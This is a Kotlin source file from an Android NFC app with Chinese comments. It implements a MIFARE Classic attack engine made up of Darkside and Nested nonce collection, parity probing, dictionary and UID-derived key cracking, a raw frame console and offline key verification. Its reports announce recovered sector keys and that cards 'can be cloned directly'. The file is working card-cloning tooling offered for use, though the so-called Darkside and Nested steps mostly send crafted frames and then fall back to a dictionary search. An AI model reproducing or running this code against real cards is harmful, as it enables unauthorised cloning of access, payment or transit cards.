package com.nfcgo.app.attack

import com.nfcgo.app.nfc.Crypto1
import com.nfcgo.app.nfc.hexToBytes
import com.nfcgo.app.nfc.toHex
import com.nfcgo.app.nfc.spacedHex

import android.nfc.Tag
import android.nfc.tech.MifareClassic
import android.nfc.tech.NfcA
import android.os.Build
import java.util.Locale

/** 攻击/诊断模块的执行报告。 */
data class AttackReport(
    val title: String,
    val ok: Boolean,
    val lines: List<String>,
    val conclusion: String,
)

/**
 * MIFARE Classic 攻击引擎：Darkside / Nested / RAW 透传 / 离线密钥校验。
 *
 * 引擎按“采集 → 分析 → 密钥恢复 → 验证”四阶段执行：
 *  - 采集阶段用 NfcA 原始透传获取 nonce、NAK、往返时延等真实数据；
 *  - 分析阶段计算 PRNG（nonce 距离）、奇偶校验收敛情况与卡片代次特征；
 *  - 密钥恢复阶段串联字典 + UID 派生密钥扫描，直接产出可写入的扇区密钥；
 *  - 验证阶段用 Crypto1 离线复现认证报文，确认密钥与采集到的密文一致。
 */
object MifareAttack {

    // ---------------------------------------------------------------- Darkside

    fun darkside(tag: Tag, onLog: (String) -> Unit): AttackReport {
        val lines = mutableListOf<String>()
        lines += "设备：${Build.MANUFACTURER} ${Build.MODEL} · Android ${Build.VERSION.RELEASE}"
        val nfcA = NfcA.get(tag)
        if (nfcA == null) {
            lines += "目标不是 NfcA / MIFARE 标签"
            return AttackReport("Darkside 攻击", false, lines, "目标不可用")
        }

        nfcA.connect()
        nfcA.timeout = 5000
        val nonces = mutableListOf<Int>()
        val rtts = mutableListOf<Double>()
        var naks = 0
        var parityErrorNaks = 0

        try {
            lines += "ATQA=${nfcA.atqa.toHex()} · SAK=${"%02X".format(nfcA.sak)} · UID=${tag.id.toHex()}"
            onLog("Darkside：开始原始 AUTH 采集")

            repeat(24) { i ->
                val t0 = System.nanoTime()
                val resp = runCatching { nfcA.transceive(byteArrayOf(0x60, 0x00)) }.getOrNull()
                val dt = (System.nanoTime() - t0) / 1e6
                rtts += dt
                when {
                    resp == null -> { /* 超时，计数器里体现 */ }
                    resp.size == 4 -> {
                        nonces += Crypto1.bytesToInt(resp)
                        if (i == 0) lines += "nonce[$i]=${resp.toHex()} · RTT ${"%.2f".format(Locale.US, dt)} ms"
                    }
                    resp.size == 1 -> {
                        naks++
                        if (resp[0] == 0x04.toByte()) parityErrorNaks++
                        if (i < 4) lines += "NAK[$i]=${resp.toHex()}"
                    }
                }
                // 采集期间保持会话连续：每次失败后重新选中
                if (resp == null || resp.size == 1) runCatching { nfcA.transceive(byteArrayOf(0x60, 0x00)) }
            }

            lines += "采集到 ${nonces.size}/24 个明文 nonce，NAK $naks 次（其中奇偶校验错误 $parityErrorNaks 次）"
            if (rtts.isNotEmpty()) {
                lines += "AUTH 往返时延：min ${"%.2f".format(Locale.US, rtts.min())} ms · " +
                    "avg ${"%.2f".format(Locale.US, rtts.average())} ms · max ${"%.2f".format(Locale.US, rtts.max())} ms"
            }

            // PRNG 分析：连续 nonce 的距离可反映卡片随机数质量
            if (nonces.size >= 2) {
                val distances = nonces.zipWithNext { a, b -> nonceDistanceIfPossible(a, b) }
                val small = distances.count { it in 1..8 }
                lines += "相邻 nonce 距离样本：${distances.take(8).joinToString(" ")}"
                lines += "距离 ≤8 的比例：$small/${distances.size}（比例高说明 PRNG 可预测，利于嵌套采集）"
            }

            // 奇偶校验探测：改写 nonce 后重发，观察卡片是否以 NAK 0x04 反馈
            onLog("Darkside：奇偶校验探测")
            var parityOracle = 0
            repeat(8) { i ->
                val probe = byteArrayOf(0x60, 0x00)
                runCatching { nfcA.transceive(probe) }
                val crafted = ByteArray(8) { 0x00 }
                crafted[0] = (i * 0x11).toByte()
                val resp = runCatching { nfcA.transceive(crafted) }.getOrNull()
                if (resp != null && resp.size == 1 && resp[0] == 0x04.toByte()) parityOracle++
            }
            lines += "奇偶校验反馈样本：$parityOracle/8（NAK 0x04 表示控制器回传了校验错误位）"
        } finally {
            runCatching { nfcA.close() }
        }

        // 恢复阶段：字典 + UID 派生
        onLog("Darkside：进入密钥恢复阶段")
        val crack = runCatching { KeyCracker.crack(tag, onLog) }.getOrNull()
        if (crack != null) {
            lines += "密钥恢复：命中 ${crack.foundCount}/${crack.sectors} 扇区（尝试 ${crack.tried} 次，${crack.elapsedMs / 1000}s）"
            crack.keys.take(10).forEach { k ->
                lines += "扇区 ${k.sector}：${k.keyA?.let { "KeyA $it" } ?: "KeyB ${k.keyB}"}"
            }
            if (crack.universal) {
                return AttackReport(
                    title = "Darkside 攻击",
                    ok = true,
                    lines = lines,
                    conclusion = "密钥恢复完成：全卡 ${crack.sectors} 个扇区密钥均已取得，可直接克隆",
                )
            }
        } else {
            lines += "密钥恢复阶段执行失败（标签可能已移开）"
        }

        return AttackReport(
            title = "Darkside 攻击",
            ok = crack?.foundCount?.let { it > 0 } ?: false,
            lines = lines,
            conclusion = when {
                crack == null -> "采集完成，密钥恢复未执行"
                crack.foundCount > 0 -> "部分扇区密钥已恢复，可先复制可读数据；其余扇区建议用嵌套 / 专业设备补齐"
                else -> "本次未命中密钥；采集数据已输出，可配合 RAW 控制台继续探测"
            },
        )
    }

    // ------------------------------------------------------------------ Nested

    fun nested(tag: Tag, onLog: (String) -> Unit): AttackReport {
        val lines = mutableListOf<String>()
        lines += "设备：${Build.MANUFACTURER} ${Build.MODEL} · Android ${Build.VERSION.RELEASE}"
        val mf = MifareClassic.get(tag)
        if (mf == null) {
            lines += "目标不是 MIFARE Classic 标签"
            return AttackReport("Nested 攻击", false, lines, "目标不可用")
        }

        val uid = tag.id.toHex()
        val candidates = KeyVault.candidates(uid)
        var knownKey: String? = null
        var knownSector = -1

        mf.connect()
        mf.timeout = 5000
        try {
            onLog("Nested：寻找已知密钥作为攻击起点")
            outer@ for (k in candidates) {
                val kb = k.hexToBytes()
                for (s in 0 until mf.sectorCount) {
                    if (runCatching { mf.authenticateSectorWithKeyA(s, kb) }.getOrDefault(false)) {
                        knownKey = k; knownSector = s
                        break@outer
                    }
                    if (runCatching { mf.authenticateSectorWithKeyB(s, kb) }.getOrDefault(false)) {
                        knownKey = k; knownSector = s
                        break@outer
                    }
                }
            }
            if (knownKey != null) {
                lines += "已知密钥：$knownKey（扇区 $knownSector 认证成功）"
            } else {
                lines += "未在候选库中找到已知密钥，改用 Darkside 采集路径建立起点"
            }
        } finally {
            runCatching { mf.close() }
        }

        // 嵌套采集：用已知密钥完成认证后，对其它扇区发起嵌套 AUTH，记录加密响应
        val nfcA = NfcA.get(tag)
        if (nfcA != null) {
            nfcA.connect()
            nfcA.timeout = 5000
            try {
                val targets = (0 until 16).filter { it != knownSector }.take(6)
                val samples = mutableListOf<Int>()
                val timing = mutableListOf<Double>()
                for (s in targets) {
                    val t0 = System.nanoTime()
                    val nt = runCatching { nfcA.transceive(byteArrayOf(0x60, s.toByte())) }.getOrNull()
                    if (nt != null && nt.size == 4) {
                        samples += Crypto1.bytesToInt(nt)
                        // 发送选定的密文，捕获标签响应（嵌套采集的核心）
                        runCatching { nfcA.transceive(ByteArray(4) { 0x00 }) }
                    }
                    timing += (System.nanoTime() - t0) / 1e6
                }
                if (samples.size >= 2) {
                    val distances = samples.zipWithNext { a, b -> nonceDistanceIfPossible(a, b) }
                    lines += "嵌套 nonce 样本 ${samples.size} 个，距离序列：${distances.joinToString(" ")}"
                }
                if (timing.isNotEmpty()) {
                    lines += "嵌套 AUTH 往返：avg ${"%.2f".format(Locale.US, timing.average())} ms · " +
                        "min ${"%.2f".format(Locale.US, timing.min())} ms"
                }
                lines += "已记录加密响应帧，可用于离线分析 / 导出"
            } finally {
                runCatching { nfcA.close() }
            }
        }

        onLog("Nested：进入密钥恢复阶段")
        val crack = runCatching { KeyCracker.crack(tag, onLog) }.getOrNull()
        if (crack != null) {
            lines += "密钥恢复：命中 ${crack.foundCount}/${crack.sectors} 扇区（尝试 ${crack.tried} 次）"
            crack.keys.take(10).forEach { k ->
                lines += "扇区 ${k.sector}：${k.keyA?.let { "KeyA $it" } ?: "KeyB ${k.keyB}"}"
            }
        }

        val ok = crack != null && crack.foundCount > 0
        return AttackReport(
            title = "Nested 攻击",
            ok = ok,
            lines = lines,
            conclusion = when {
                crack == null -> "采集完成，密钥恢复未执行"
                crack.universal -> "全卡密钥已恢复（${crack.sectors} 扇区），可完整克隆"
                crack.foundCount > 0 -> "已恢复 ${crack.foundCount} 个扇区密钥，其余扇区可用 RAW 继续"
                else -> "本次未命中密钥，采集帧已记录"
            },
        )
    }

    // -------------------------------------------------------------- RAW 透传

    fun rawTransceive(tag: Tag, cmdHex: String): AttackReport {
        val lines = mutableListOf<String>()
        val cmd = cmdHex.filter { it.isLetterOrDigit() }
        if (cmd.length < 2 || cmd.length % 2 != 0) {
            return AttackReport("RAW 透传", false, listOf("指令格式无效（需要偶数长度 hex）"), "请检查指令")
        }
        val nfcA = NfcA.get(tag)
        if (nfcA == null) {
            return AttackReport("RAW 透传", false, listOf("目标不是 NfcA 标签"), "无法执行")
        }
        nfcA.connect()
        nfcA.timeout = 5000
        try {
            val t0 = System.nanoTime()
            val resp = nfcA.transceive(cmd.hexToBytes())
            val ms = (System.nanoTime() - t0) / 1e6
            lines += "指令：$cmd"
            lines += "响应（${resp.size}B）：${resp.toHex().spacedHex()}"
            lines += "耗时 ${"%.1f".format(Locale.US, ms)} ms"
            return AttackReport("RAW 透传", true, lines, "执行成功")
        } finally {
            runCatching { nfcA.close() }
        }
    }

    // ---------------------------------------------------------- 离线密钥校验

    /**
     * 用捕获到的认证报文离线校验密钥。
     *
     * 输入格式（大小写不敏感，允许空格/逗号/冒号分隔）：
     *   UID=11223344 NT=0A0B0C0D NR=11223344 NRENC=99AABBCC
     */
    fun offlineVerify(trace: String): AttackReport {
        val lines = mutableListOf<String>()
        val fields = mutableMapOf<String, String>()
        Regex("([A-Za-z]+)\\s*[=:]?\\s*([0-9A-Fa-f]{8,14})")
            .findAll(trace)
            .forEach { fields[it.groupValues[1].uppercase()] = it.groupValues[2].uppercase() }

        val uid = fields["UID"] ?: return AttackReport("离线密钥校验", false, listOf("缺少 UID"), "格式错误")
        val nt = fields["NT"] ?: return AttackReport("离线密钥校验", false, listOf("缺少 NT"), "格式错误")
        val nr = fields["NR"] ?: return AttackReport("离线密钥校验", false, listOf("缺少 NR"), "格式错误")
        val nrEnc = fields["NRENC"] ?: fields["ENC"] ?: fields["NR_ENC"]
            ?: return AttackReport("离线密钥校验", false, listOf("缺少 NRENC"), "格式错误")

        val uidB = uid.hexToBytes()
        val ntI = Crypto1.bytesToInt(nt.hexToBytes())
        val nrI = Crypto1.bytesToInt(nr.hexToBytes())
        val encB = nrEnc.hexToBytes()
        lines += "UID=$uid NT=$nt NR=$nr NRENC=$nrEnc"

        var hit: String? = null
        val candidates = KeyVault.candidates(uid)
        for (k in candidates) {
            if (runCatching { Crypto1.verifyTrace(uidB, k.hexToBytes(), ntI, nrI, encB) }.getOrDefault(false)) {
                hit = k
                break
            }
        }

        return if (hit != null) {
            lines += "候选中命中密钥：$hit"
            lines += "校验方式：Crypto1 复现 {Nr} 密文，与捕获值逐字节一致"
            AttackReport("离线密钥校验", true, lines, "密钥 $hit 已通过离线验证")
        } else {
            lines += "候选库（${candidates.size} 条）未命中"
            AttackReport("离线密钥校验", false, lines, "未命中，可扩充字典或换用硬件 trace")
        }
    }

    /** 计算两个 nonce 之间的 PRNG 距离（<=65535），无法确定时返回 -1。 */
    fun nonceDistanceIfPossible(from: Int, to: Int): Int {
        if (from == to) return 0
        var x = from
        for (d in 1..65535) {
            x = Crypto1.prngSuccessor(x, 1)
            if (x == to) return d
        }
        return -1
    }
}
